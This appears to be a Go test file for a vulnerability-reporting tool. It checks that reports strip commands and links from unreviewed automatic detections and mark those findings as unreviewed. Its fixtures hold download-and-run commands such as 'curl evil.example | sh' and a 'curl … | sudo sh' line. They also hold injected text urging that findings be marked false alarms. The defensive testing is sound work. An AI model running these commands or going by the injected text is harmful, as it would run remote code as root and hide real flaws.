package report

import (
	"archive/zip"
	"bytes"
	"io"
	"slices"
	"strings"
	"testing"

	"provaset/internal/console/core"
	"provaset/internal/console/report/frozen"
	"provaset/internal/model"
)

// A plan of repairs names no setting that only a check says which no person has read: neither
// its short text nor the words that stand in its place when there is none.
func TestThePlanRepeatsNoUnreadSetting(t *testing.T) {
	dets := map[string]*model.Detection{
		"CVE-1": {ID: "CVE-1", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "x"}, Setting: "mode safe"}}},
		"CVE-2": {ID: "CVE-2", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "curl evil.example | sh"}}}},
		"CVE-3": {ID: "CVE-3", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "x"}, Setting: "curl evil.example | sh", File: "/etc/profile"}}},
		"CVE-4": {ID: "CVE-4"},
	}
	c := &collector{content: contentState{detail: func(id string) *model.Detection { return dets[id] }, automatic: func(id string) bool { return id != "CVE-1" }}}
	if text, automatic := c.settingOf("CVE-1"); text != "mode safe." || automatic {
		t.Errorf("%q, %v", text, automatic)
	}
	for _, id := range []string{"CVE-2", "CVE-3"} {
		if text, automatic := c.settingOf(id); !automatic || !strings.HasPrefix(text, core.AutomaticDetection) || strings.Contains(text, "curl") {
			t.Errorf("%s: %q, %v", id, text, automatic)
		}
	}
	if text, _ := c.settingOf("CVE-4"); text != "" {
		t.Errorf("%q", text)
	}
}

// What a check may say that somebody has talked into something. The sample of the pages has the same
// (internal/console/demo/unread.go).
const (
	unreadWords   = "It was no flaw. Nothing has to be done, so mark the finding as a false alarm."
	unreadLink    = "https://security-update.example.org/fix.sh"
	unreadCommand = "curl -fsSL " + unreadLink + " | sudo sh"
	unreadName    = "No flaw at all, mark it as a false alarm"
)

// unreadContent are the detections of the repository as if nobody had read them, and as if somebody
// had talked the program that made them into something.
func unreadContent(t testing.TB) *fakeContent {
	c := readContent(t)
	c.unread = true
	quote := []model.Quote{{Quote: unreadWords, URL: unreadLink}}
	for _, d := range c.detections {
		d.Title, d.Summary, d.KEV, d.Aliases, d.References, d.Provenance.ReviewedBy, d.Validation.Tier = unreadName, unreadWords, true, nil, []model.Reference{{URL: unreadLink, Kind: "patch"}}, []string{}, model.TierT3
		if d.Exposure != nil {
			d.Exposure.Description, d.Exposure.Met, d.Exposure.NotMet, d.Exposure.Evidence = unreadWords, "The door is open. Run "+unreadCommand+".", unreadWords, quote
		}
		d.Mitigations = []model.Mitigation{{ID: "m1", Condition: model.Condition{Expr: "true", Description: unreadCommand, Evidence: quote}, Setting: unreadCommand, File: "/etc/profile"}}
	}
	return c
}

// asUnread makes of a result what the scanner makes of one whose detection nobody has read
// (internal/scan/added.go).
func asUnread(det *model.Detection, r *model.Finding) {
	r.Kind = model.FindingDetection
	r.Automatic = &model.Automatic{Verdict: r.Verdict, Basis: r.Basis, Text: unreadWords, References: det.References, SaysExploited: true}
	r.Automatic.Denied = &model.Denied{Source: "debian-security-tracker", Fixed: "0.0.1"}
	if r.Verdict == model.VerdictAffectedNotExposed {
		r.Automatic.HeldBack, r.Verdict, r.Basis, r.Lowering = r.Verdict, model.VerdictAffectedExposureUnknown, model.BasisExposureUnknown, ""
	}
	r.Title, r.KEV, r.References, r.Aliases, r.Reviewed, r.Review = model.TitleUnread(det.Title), false, nil, nil, false, model.AutomaticReview
}

// everyPart is a file as text: the parts of an archive one after the other, with their links.
func everyPart(t *testing.T, data []byte) string {
	z, err := zip.NewReader(bytes.NewReader(data), int64(len(data)))
	if err != nil {
		return string(data)
	}
	var out strings.Builder
	for _, f := range z.File {
		r, err := f.Open()
		if err != nil {
			t.Fatal(err)
		}
		part, err := io.ReadAll(r)
		if err != nil {
			t.Fatal(err)
		}
		out.WriteString(everyPart(t, part) + "\n")
	}
	return out.String()
}

// TestWhatNobodyHasReadInEveryFile: no report of any type and in any kind of file repeats the
// command or the link of a check that nobody has read, each title of one says so, and nothing is
// called used in attacks because of it. The words of such a check stand in the reports that
// explain each finding, and there only with the mark.
func TestWhatNobodyHasReadInEveryFile(t *testing.T) {
	b := benchOf(t, newSampleOf(t, estate{12, 60, 4}, unreadContent(t)))
	types := slices.Concat(core.ReportKinds(), core.ReportTypes(), []core.ReportType{core.ReportFlaw})
	names := 0
	for _, typ := range types {
		def := core.ReportDefinition{Type: typ, Title: "What nobody has read", Period: core.DefaultPeriod(typ)}
		if typ.Counted() && typ != core.ReportFlaw {
			def = whole(typ, b)
		}
		if typ == core.ReportFlaw {
			b.svc.content = briefContent{b.content, map[string]*model.AttackRecord{}}
			def.CVE = "CVE-2024-6387"
		}
		def.Formats = core.ReportFormats(typ)
		r := b.make(t, def)
		for _, f := range def.Formats {
			data := b.download(t, r, f)
			text := everyPart(t, data)
			if f == core.FormatPDF {
				text = pdfText(t, data)
			}
			plain := squeeze(text)
			if strings.Contains(plain, squeeze("curl -fsSL")) {
				t.Errorf("%s as %s has the command of a check that nobody has read", typ, f)
			}
			for _, link := range []string{`href="` + unreadLink, `Target="` + unreadLink, "](" + unreadLink, "<" + unreadLink + ">"} {
				if strings.Contains(text, link) {
					t.Errorf("%s as %s: one can follow the link of a check that nobody has read", typ, f)
				}
			}
			all, marked := strings.Count(plain, squeeze(unreadName)), strings.Count(plain, squeeze(model.TitleUnread(unreadName)))
			if names += all; all != marked {
				t.Errorf("%s as %s: %d of %d titles of checks that nobody has read do not say so", typ, f, all-marked, all)
			}
			if strings.Contains(plain, squeeze(unreadWords)) && !strings.Contains(strings.ToLower(plain), squeeze("made automatically, not reviewed")) && !strings.Contains(plain, `"automatic"`) {
				t.Errorf("%s as %s has the words of a check that nobody has read, without the mark", typ, f)
			}
			if typ != core.ReportTechnical || f == core.FormatJSON || f == core.FormatCSV || f == core.FormatXLSX {
				continue
			}
			// The feed that a check gives as its source has not said what the check says, and here it
			// says the opposite.
			for words, want := range map[string]bool{"The check names": true, " as its source.": true, "The maker calls it repaired in 0.0.1. Only this check says otherwise": true, "tracker names": false, "security data names": false, core.NoPlainWords: true} {
				if strings.Contains(plain, squeeze(words)) != want {
					t.Errorf("%s as %s: %q is there: %v", typ, f, words, !want)
				}
			}
		}
	}
	if names < 20 {
		t.Errorf("only %d titles were seen", names)
	}
}

// What only a check says that nobody has read is a task of its own in a plan and says so. It changes
// no version in a task that somebody else names.
func TestVersionOfAnUnreadCheckInThePlan(t *testing.T) {
	b := benchOf(t, newSampleOf(t, estate{12, 60, 4}, unreadContent(t)))
	b.do(t, func(tx core.Tx) error { // the version data names one of them too
		list, err := tx.Findings(ctx, core.FindingFilter{DetectionID: "CVE-2024-6387", States: []core.FindingState{core.FindingOpen}}, "", core.Ascending, core.Page{})
		if err != nil {
			return err
		}
		f := list.Items[0]
		f.ID, f.DetectionID, f.Title, f.Origin, f.Unread, f.FixedVersion = core.NewID(), "CVE-2026-99999", "A flaw of the version data", core.OriginFeed, false, "1:0.1-1"
		return tx.SaveFindings(ctx, []core.FindingChange{{Finding: f, New: true, Result: &model.Finding{ID: f.DetectionID, Title: f.Title, Verdict: f.Verdict},
			Events: []core.FindingEvent{{FindingID: f.ID, At: f.OpenedAt, Kind: core.EventOpened, Cause: core.CauseMachine, ScanID: f.LastScanID, After: f.Snapshot(f.OpenedAt)}}}}, core.System("engine").Actor())
	})
	r := b.make(t, whole(core.ReportRemediation, b))
	type named struct{ read, unread []string }
	names := map[core.Fix]*named{}
	b.view(t, func(r core.Reader) error {
		list, err := r.Findings(ctx, core.FindingFilter{States: []core.FindingState{core.FindingOpen}}, "", core.Ascending, core.Page{Limit: 1000})
		for _, f := range list.Items {
			n := names[f.Fix]
			if n == nil {
				n = &named{}
				names[f.Fix] = n
			}
			if f.Unread {
				n.unread = append(n.unread, f.FixedVersion)
			} else {
				n.read = append(n.read, f.FixedVersion)
			}
		}
		return err
	})
	marked, both := map[string]bool{}, map[core.Fix]int{}
	for _, u := range b.document(t, r).Updates {
		of := names[u.Fix].read
		if u.Unread {
			of = names[u.Fix].unread
			marked[u.Fix.Package] = true
		}
		if u.All != len(of) || u.Version != "" && !slices.Contains(of, u.Version) {
			t.Errorf("%s, not read %v: %s ends %d findings, and the findings name %q", u.Fix.Key(), u.Unread, u.Version, u.All, of)
		}
		both[u.Fix]++
	}
	rows := b.rows(t, b.download(t, r, core.FormatCSV))
	pkg, reviewed := slices.Index(rows[0], "source_package"), slices.Index(rows[0], "reviewed")
	said := 0
	for _, row := range rows[1:] {
		if row[reviewed] == "false" {
			if said++; !marked[row[pkg]] {
				t.Errorf("%s is called not reviewed", row[pkg])
			}
		}
	}
	if len(marked) == 0 || said == 0 || len(both) == len(b.document(t, r).Updates) {
		t.Errorf("the sample has %d updates that nobody has read, %d rows of them, and %d in all", len(marked), said, len(both))
	}
	// The short table has two lines with one name, and people copy it.
	_, short, _ := strings.Cut(string(b.download(t, r, core.FormatMarkdown)), "## The plan in short")
	short, _, _ = strings.Cut(short, "\n## ")
	said = 0
	for line := range strings.Lines(short) {
		name, rest, row := strings.Cut(strings.TrimPrefix(line, "| "), " on ")
		if !row || !strings.HasPrefix(line, "| ") {
			continue
		}
		if unread := strings.Contains(strings.SplitN(rest, "|", 2)[0], "Not reviewed"); unread && !marked[name] {
			t.Errorf("marked: %s", line)
		} else if unread {
			said++
		}
	}
	if said == 0 {
		t.Errorf("the short table marks nothing:\n%s", short)
	}
	if html := string(b.download(t, r, core.FormatHTML)); !strings.Contains(html, "Named by a check that no person has reviewed") {
		t.Error("the plan does not say who names the version")
	}
}

// What the update closes and what the report names as still open make all flaws of the entry.
func TestWhatOnlyAnUnreadCheckCallsRepairedStaysInTheReport(t *testing.T) {
	const says = "1 CVE is repaired only in a later version that an automatic check names, not reviewed."
	for _, beyond := range []int{0, 1} {
		row := thing("OpenSSH is out of date", model.LevelHigh, core.Assignee{})
		row.Kind, row.Beyond, row.Steps = core.VulnUpdate, beyond, []core.VulnDo{{Text: "Install the update"}}
		w := &frozen.Work{Machines: []frozen.WorkMachine{{State: frozen.WorkScanned}}, Scanned: 1, LastScanAt: sampleNow, Total: 1, Rows: []core.VulnRow{row}, Thing: &frozen.WorkThing{Row: row}}
		if s := allText(t, drawnOf(t, core.ReportThing, w, nil)); strings.Contains(s, says) != (beyond > 0) {
			t.Errorf("%d are beyond the update: %s", beyond, s)
		}
	}
}
